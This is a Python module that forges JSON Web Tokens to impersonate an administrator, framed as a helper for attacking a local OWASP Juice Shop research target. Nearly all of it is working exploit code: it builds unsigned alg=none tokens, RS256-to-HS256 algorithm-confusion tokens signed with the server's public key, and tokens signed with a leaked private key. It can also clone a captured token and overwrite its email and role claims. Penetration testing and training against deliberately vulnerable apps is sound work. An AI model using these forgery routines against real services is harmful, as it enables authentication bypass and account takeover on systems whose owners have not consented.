"""JWT forging helper for Chain 2 (`jwt_forgery_to_admin`) against the LOCAL,
authorized OWASP Juice Shop research target.

Juice Shop issues RS256-signed JWTs. Its documented token-forgery challenges
rely on verification weaknesses. This module produces *candidate* forged tokens
for each documented strategy; it does NOT assume any particular one is accepted.
WHICH strategy a given Juice Shop build actually accepts — and the exact claim
shape and admin endpoint — must be confirmed empirically against the running
instance (see data/seeded_targets/README.md, Chain 2, all tagged [VERIFY]).

Strategies:
  - "none"         : header alg=none, empty signature. Needs no key.
  - "hs256_secret" : HMAC-SHA256 signed with a caller-supplied secret. For the
                     RS256->HS256 algorithm-confusion class (CWE-327), the secret
                     is the server's RSA *public* key PEM (exact bytes).
  - "rs256_key"    : RS256 signed with a caller-supplied RSA private key PEM
                     (e.g. a known/leaked signing key).

PyJWT is imported lazily so the rest of the toolchain still imports without it.
RS256 additionally needs PyJWT's crypto extra (`pip install "PyJWT[crypto]"`).
"""

from __future__ import annotations

import base64
import json

FORGE_STRATEGIES = ("none", "hs256_secret", "rs256_key")


def _b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _jwt():
    """Lazy PyJWT import with a clear install hint."""
    try:
        import jwt  # PyJWT
        return jwt
    except ImportError as e:  # pragma: no cover - env-dependent
        raise RuntimeError(
            "PyJWT is required for JWT forging. Install it with "
            "'pip install \"PyJWT[crypto]\"'."
        ) from e


def _deep_merge(base: dict, overrides: dict) -> dict:
    """Recursively merge `overrides` into a copy of `base` (so overriding
    {'data': {'email': x}} keeps the other keys inside 'data')."""
    out = dict(base)
    for k, v in overrides.items():
        if isinstance(v, dict) and isinstance(out.get(k), dict):
            out[k] = _deep_merge(out[k], v)
        else:
            out[k] = v
    return out


def decode_unverified(token: str) -> tuple[dict, dict]:
    """Return (header, payload) of a JWT WITHOUT verifying its signature —
    used to clone the structure/claims of a captured token."""
    jwt = _jwt()
    header = jwt.get_unverified_header(token)
    payload = jwt.decode(token, options={"verify_signature": False})
    return header, payload


def forge_none(claims: dict) -> str:
    """Build an unsigned token (alg=none, empty signature). No key needed."""
    header = {"alg": "none", "typ": "JWT"}
    h = _b64url(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url(json.dumps(claims, separators=(",", ":")).encode())
    return f"{h}.{p}."


def forge_hs256(claims: dict, secret) -> str:
    """Sign claims with HS256 using `secret`. For RS256->HS256 confusion, pass
    the server's RSA public-key PEM (exact string) as `secret`."""
    token = _jwt().encode(claims, secret, algorithm="HS256")
    return token.decode() if isinstance(token, bytes) else token


def forge_rs256(claims: dict, private_key_pem) -> str:
    """Sign claims with RS256 using a supplied RSA private key PEM.
    Requires PyJWT's crypto extra (cryptography)."""
    token = _jwt().encode(claims, private_key_pem, algorithm="RS256")
    return token.decode() if isinstance(token, bytes) else token


def forge(claims: dict, strategy: str, *, secret=None, private_key=None) -> str:
    """Forge a token for one strategy. Raises ValueError on missing inputs."""
    if strategy == "none":
        return forge_none(claims)
    if strategy == "hs256_secret":
        if secret is None:
            raise ValueError(
                "hs256_secret requires `secret` (e.g. the RS256 public-key PEM)")
        return forge_hs256(claims, secret)
    if strategy == "rs256_key":
        if private_key is None:
            raise ValueError("rs256_key requires `private_key` (RSA private-key PEM)")
        return forge_rs256(claims, private_key)
    raise ValueError(f"unknown strategy '{strategy}'; choose from {FORGE_STRATEGIES}")


def forge_from_token(original: str, overrides: dict, strategy: str, *,
                     secret=None, private_key=None) -> str:
    """Clone a captured token's claims, deep-merge `overrides`, and re-forge.
    Preserves fields the server expects (iat, data.*, …) while changing only
    what you override (e.g. the account email/role)."""
    _, payload = decode_unverified(original)
    merged = _deep_merge(payload, overrides)
    return forge(merged, strategy, secret=secret, private_key=private_key)


def candidate_tokens(claims: dict, *, public_key=None, private_key=None) -> dict:
    """Produce one forged token per strategy whose inputs are available.
    Returns {strategy: token}; strategies lacking their key are skipped. The
    validator then tries each against the target to see which (if any) the
    instance accepts — the empirical step this module deliberately leaves open."""
    out = {"none": forge_none(claims)}
    if public_key is not None:
        out["hs256_secret"] = forge_hs256(claims, public_key)
    if private_key is not None:
        out["rs256_key"] = forge_rs256(claims, private_key)
    return out


if __name__ == "__main__":
    # Offline self-check: forging works without any target or network.
    demo_claims = {"data": {"email": "admin@juice-sh.op", "role": "admin"},
                   "iat": 1700000000}
    print("none        :", forge_none(demo_claims)[:60], "…")
    print("hs256_secret:", forge_hs256(demo_claims, "PUBLIC_KEY_PEM_HERE")[:60], "…")
    hdr, pl = decode_unverified(forge_none(demo_claims))
    print("round-trip  :", hdr, pl)
